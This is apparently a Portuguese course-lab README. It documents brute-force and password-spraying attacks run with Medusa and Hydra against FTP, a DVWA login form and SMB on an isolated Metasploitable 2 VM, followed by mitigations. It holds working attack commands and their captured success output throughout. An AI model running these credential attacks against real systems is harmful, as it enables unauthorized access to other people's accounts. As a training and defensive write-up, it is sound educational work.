# Força Bruta com Medusa — Lab Kali + Metasploitable 2

Laboratório isolado em rede *host-only* para simular ataques de força bruta com a ferramenta **Medusa** contra três serviços (FTP, formulário web no DVWA e SMB), validar os acessos obtidos e documentar as medidas de prevenção.

> Projeto do desafio de cibersegurança (DIO). Todas as evidências foram geradas em ambiente de laboratório controlado.

---

## Objetivos e escopo

**Objetivo.** Montar um laboratório isolado com duas máquinas virtuais — Kali Linux (atacante) e Metasploitable 2 (alvo) — executar ataques de força bruta com o Medusa e documentar como se defender deles.

**O que é testado**

- Força bruta de credenciais no serviço **FTP** (porta 21) do Metasploitable.
- Automação de tentativas de login no **formulário web do DVWA** (HTTP).
- **Password spraying** em **SMB** (portas 139/445) com enumeração prévia de usuários.

**Limites do laboratório**

- Nada roda contra sistemas de terceiros, internet ou rede corporativa.
- A rede do lab é *host-only*, sem saída para a internet.
- O foco é entender o ataque para saber preveni-lo.

**Ferramentas:** VirtualBox, Kali Linux, Medusa, nmap, enum4linux, smbclient, Metasploitable 2 e DVWA.

---

## ⚠️ Aviso legal e de segurança

Tudo aqui roda **apenas** em um ambiente de laboratório isolado, montado por mim, com máquinas que eu controlo.

- Força bruta contra sistemas de terceiros é **crime** (no Brasil, Lei 12.737/2012 — invasão de dispositivo informático). Só se testa o que é seu ou o que há autorização explícita por escrito para testar.
- O **Metasploitable 2 é vulnerável de propósito**. Nunca deve ser exposto à internet nem à rede local. Usei sempre **rede host-only** no VirtualBox — nunca NAT nem Bridge.
- Nenhuma das senhas deste lab é reutilizada em contas reais.

---

## Fundamentação teórica

### Principais tipos de ataque de autenticação

| Ataque | Como funciona | Observação |
| --- | --- | --- |
| Força bruta | testa todas as combinações possíveis de senha para um usuário | lento, mas sempre acha se tiver tempo |
| Ataque de dicionário | testa senhas de uma lista (wordlist) pronta | mais rápido; é o que usamos neste lab |
| Password spraying | **uma** senha comum contra **muitos** usuários | evita travar contas por excesso de tentativas |
| Credential stuffing | pares usuário:senha vazados de outros sites | explora o reuso de senha entre serviços |

**Password spraying × credential stuffing:**

- **Password spraying** aposta que, num grupo grande de usuários, alguém usa uma senha fraca e óbvia (tipo `Brasil@2024`). Testa poucas senhas contra muitas contas — e passa despercebido, porque cada conta recebe só 1 ou 2 tentativas.
- **Credential stuffing** usa listas de usuário:senha que já vazaram em outros sites, apostando que a pessoa **reusou a mesma senha**. Não é adivinhação — é reaproveitamento de vazamento.

### Ferramentas de força bruta no Kali Linux

Elas se dividem em dois grupos: **online** (atacam o serviço rodando) e **offline** (quebram hashes já capturados).

| Ferramenta | Tipo | Forte em | Onde aparece aqui |
| --- | --- | --- | --- |
| **Medusa** | online | serviços de rede em paralelo (FTP, SSH, SMB...) | ferramenta principal |
| **Hydra** | online | muito versátil; ótima para formulários web | Cenário 2 (DVWA) |
| **Ncrack** | online | serviços de rede; integra com o nmap | RDP, SSH |
| **Patator** | online | modular e flexível; útil quando os outros falham | alternativa |
| **WPScan** | online | específica para WordPress (enumera e ataca) | sites WordPress |
| **John the Ripper** | offline | quebra hashes capturados (ex.: `/etc/shadow`) | pós-exploração |

---

## Arquitetura do laboratório

Duas VMs na mesma rede *host-only* (`192.168.56.0/24`, padrão do VirtualBox), sem acesso à internet — isolando o alvo vulnerável.

| Máquina | Sistema | Papel | Rede | IP |
| --- | --- | --- | --- | --- |
| Kali Linux | Debian-based | Atacante (roda o Medusa) | host-only | `192.168.56.0/24` |
| Metasploitable 2 | Ubuntu 8.04 | Alvo vulnerável | host-only | **192.168.56.101** |

**Serviços do alvo confirmados pelo nmap:** FTP `21` (vsftpd 2.3.4), SSH `22` (OpenSSH 4.7p1), HTTP `80` (Apache 2.2.8 — DVWA) e SMB `139/445` (Samba 3.x).

---

## 1. Preparação do ambiente

### Rede e boot

- Rede *host-only* criada no VirtualBox e aplicada nas duas VMs (Adaptador 1 → *Placa de host apenas*).
- No Metasploitable 2, o EFI foi desligado (Sistema → Placa-mãe) — ele é um Ubuntu antigo e só dá boot em BIOS legado.
- Login do Metasploitable: `msfadmin` / `msfadmin`.

### Validar conectividade

```bash
ping -c 3 192.168.56.101
```

Resultado: 3 pacotes enviados, **3 recebidos, 0% de perda** — o Kali enxerga o alvo.

![Teste de ping do Kali para o Metasploitable](evidencias/01-ping.png)

### Enumerar portas e serviços

```bash
nmap -sV -p 21,22,80,445,139 192.168.56.101
```

Saída (resumo):

```
PORT     STATE SERVICE      VERSION
21/tcp   open  ftp          vsftpd 2.3.4
22/tcp   open  ssh          OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)
80/tcp   open  http         Apache httpd 2.2.8 ((Ubuntu) DAV/2)
139/tcp  open  netbios-ssn  Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp  open  netbios-ssn  Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
MAC Address: 08:00:27:4F:E4:08 (Oracle VirtualBox virtual NIC)
```

![Varredura nmap do alvo](evidencias/02-nmap.png)

---

## 2. Wordlists

Para o lab, listas pequenas e direcionadas bastam e deixam o ataque rápido. Foram criadas no Kali com `echo -e`:

```bash
# Cenário 1 (FTP)
echo -e 'user\nmsfadmin\nadmin\nroot' > users.txt
echo -e '123456\npassword\nqwerty\nmsfadmin' > pass.txt

# Cenário 3 (SMB)
echo -e 'user\nmsfadmin\nservice' > smb_users.txt
echo -e 'password\n123456\nWelcome123\nmsfadmin' > senhas_spray.txt
```

Os arquivos estão em [`wordlists/`](wordlists/). Incluir `msfadmin` nas listas garante um acerto — ótimo para provar que o ataque funciona. Para algo mais realista, o Kali já traz a `rockyou` em `/usr/share/wordlists/rockyou.txt.gz`.

---

## 3. Cenário 1 — Força bruta em FTP com Medusa

**Alvo:** serviço FTP (porta 21) do Metasploitable.

### Comando

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6
```

| Flag | Significado |
| --- | --- |
| `-h` | IP do alvo |
| `-U` | arquivo de usuários |
| `-P` | arquivo de senhas |
| `-M ftp` | módulo do serviço FTP |
| `-t 6` | 6 tentativas em paralelo (threads) |

Criação das wordlists e disparo do ataque:

![Criação das wordlists e início do ataque com Medusa](evidencias/04-ftp-wordlists-medusa.png)

### Validação do acesso

Conexão direta ao FTP para confirmar que o serviço está ativo e aceita login:

```bash
ftp 192.168.56.101
# 220 (vsFTPd 2.3.4)
# Name: msfadmin
```

![Conexão ao serviço FTP](evidencias/03-ftp-conexao.png)

> **Observação de honestidade técnica:** as evidências acima mostram a criação das listas, o disparo do Medusa e o FTP respondendo. Como `msfadmin` está nas duas wordlists, o par `msfadmin:msfadmin` é o acerto esperado (`ACCOUNT FOUND ... [SUCCESS]`). Recomenda-se um print adicional capturando a linha de sucesso do Medusa para fechar 100% a evidência deste cenário.

---

## 4. Cenário 2 — Força bruta em formulário web (DVWA)

**Alvo:** formulário de login do DVWA (`http://192.168.56.101/dvwa`).

### Tentativa com Medusa (módulo http) e o erro encontrado

O comando testado foi:

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M http \
-m PAGE:'/dvwa/login.php' \
-m FORM:'username=^USER^&password=^PASS^&Login=Login' \
-m 'FAIL=Login failed' -t 6
```

O Medusa **recusou os parâmetros** e repetiu o aviso:

```
WARNING: Invalid method: PAGE.
WARNING: Invalid method: FORM.
WARNING: Invalid method: FAIL=Login failed.
```

![Tentativa com Medusa no formulário web e o erro de método inválido](evidencias/05-dvwa-medusa-erro.png)

**Por que falhou (aprendizado).** O módulo `http` do Medusa nessa versão (v2.3) não aceita as opções `PAGE`/`FORM`/`FAIL` passadas assim — ele as interpreta como *métodos HTTP*. Para formulário web há dois caminhos corretos:

1. **Hydra** (ferramenta padrão para formulários), que é mais direto:

```bash
hydra -l admin -P pass.txt 192.168.56.101 http-get-form \
"/dvwa/vulnerabilities/brute/:username=^USER^&password=^PASS^&Login=Login:Username and/or password incorrect.:H=Cookie: security=low; PHPSESSID=SEU_PHPSESSID"
```

2. **Medusa com o módulo `web-form`** (sintaxe diferente do `http`), consultando antes `medusa -M web-form -q`.

> **Status deste cenário:** documentado como *troubleshooting* — a tentativa, o erro e a correção. Para uma evidência de **sucesso**, basta reexecutar com o Hydra (DVWA em nível *Low*, logado, com o cookie de sessão) e capturar a linha `[80][http-get-form] ... login: admin password: password`.

---

## 5. Cenário 3 — Ataque em cadeia: enumeração SMB + password spraying

**Alvo:** SMB (Samba, portas 139/445) do Metasploitable.

> **Força bruta** = muitas senhas contra um usuário. **Password spraying** = uma senha comum contra muitos usuários (evita travar contas e passa mais despercebido).

### Passo 1 — Enumerar o alvo (enum4linux)

```bash
enum4linux -a 192.168.56.101 | tee enum4_output.txt
less enum4_output.txt
```

A enumeração confirmou o alvo (`192.168.56.101`), o workgroup `WORKGROUP`, o nome NetBIOS `METASPLOITABLE` e os serviços SMB ativos.

![Saída do enum4linux](evidencias/06-smb-enum4linux.png)

### Passo 2 — Password spraying com Medusa (módulo smbnt)

```bash
medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```

| Flag | Significado |
| --- | --- |
| `-U smb_users.txt` | lista de usuários enumerados |
| `-P senhas_spray.txt` | lista de senhas comuns |
| `-M smbnt` | módulo específico para SMB |
| `-t 2` | 2 threads por host |
| `-T 50` | até 50 hosts em paralelo |

Resultado — **acesso encontrado**:

```
ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
```

![Enumeração SMB e password spraying com Medusa (SUCCESS)](evidencias/07-smb-spray-medusa.png)

### Passo 3 — Validar o acesso com smbclient

```bash
smbclient -L //192.168.56.101 -U msfadmin
```

Com a senha errada o retorno é `NT_STATUS_LOGON_FAILURE`; com `msfadmin` o acesso é aceito e lista os compartilhamentos:

```
Sharename   Type   Comment
print$      Disk   Printer Drivers
tmp         Disk   oh noes!
opt         Disk
IPC$        IPC    IPC Service (metasploitable server (Samba 3.0.20-Debian))
ADMIN$      IPC    IPC Service (metasploitable server (Samba 3.0.20-Debian))
msfadmin    Disk   Home Directories
```

![Validação do acesso com smbclient](evidencias/08-smb-smbclient.png)

Este foi o cenário mais completo: enumeração → spraying com sucesso → acesso confirmado.

---

## 6. Mitigações e recomendações de prevenção

A força bruta só funciona porque existem **senhas fracas** e **nenhum freio** nas tentativas. As defesas atacam esses dois pontos.

**Medidas gerais**

- Senhas fortes e únicas; proibir senhas comuns com listas de bloqueio.
- MFA (autenticação em dois fatores) sempre que possível.
- Bloqueio de conta ou atraso progressivo após X tentativas falhas (*account lockout* / *rate limiting*).
- **Fail2ban** para banir automaticamente IPs com muitas falhas de login.
- Monitorar e alertar sobre picos de autenticação falha.
- Desativar serviços e contas sem uso; trocar todas as credenciais padrão.

| Serviço | Por que caiu no lab | Mitigação principal |
| --- | --- | --- |
| FTP | credencial fraca e tráfego em texto puro | trocar por SFTP/FTPS, senha forte, fail2ban, limitar por IP |
| Web (DVWA) | login sem limite de tentativas | rate limiting, CAPTCHA, lockout, MFA, log de tentativas |
| SMB | usuários enumeráveis e senhas fracas | desativar SMBv1, restringir *null session*, senha forte, lockout, segmentação de rede |

---

## 7. Conclusão e aprendizados

Com senhas fracas e sem limite de tentativas, serviços comuns caem em segundos — o SMB foi quebrado com um spray de 4 senhas. A mesma técnica que explora a falha aponta a defesa: senha forte, MFA, bloqueio de conta e monitoramento.

**Aprendizados do projeto**

- O **ataque em cadeia** (enumerar com enum4linux → spray com Medusa → validar com smbclient) foi o mais eficaz: enumerar primeiro reduz muito o esforço do ataque.
- **A ferramenta certa importa.** No formulário web, o módulo `http` do Medusa recusou a sintaxe `PAGE/FORM/FAIL`; para formulário o caminho é o Hydra (`http-get-form`) ou o módulo `web-form` do Medusa.
- **Password spraying** é mais furtivo que força bruta pura: poucas senhas contra muitos usuários evita disparar bloqueio de conta.
- A defesa mais barata e eficaz contra tudo isso é a combinação **senha forte + limite de tentativas (lockout/fail2ban)**.

---

## Estrutura do repositório

```
forca-bruta-medusa-lab/
├── README.md
├── comandos.md          # todos os comandos num só lugar
├── wordlists/
│   ├── users.txt
│   ├── pass.txt
│   ├── smb_users.txt
│   └── senhas_spray.txt
└── evidencias/
    ├── 01-ping.png
    ├── 02-nmap.png
    ├── 03-ftp-conexao.png
    ├── 04-ftp-wordlists-medusa.png
    ├── 05-dvwa-medusa-erro.png
    ├── 06-smb-enum4linux.png
    ├── 07-smb-spray-medusa.png
    └── 08-smb-smbclient.png
```
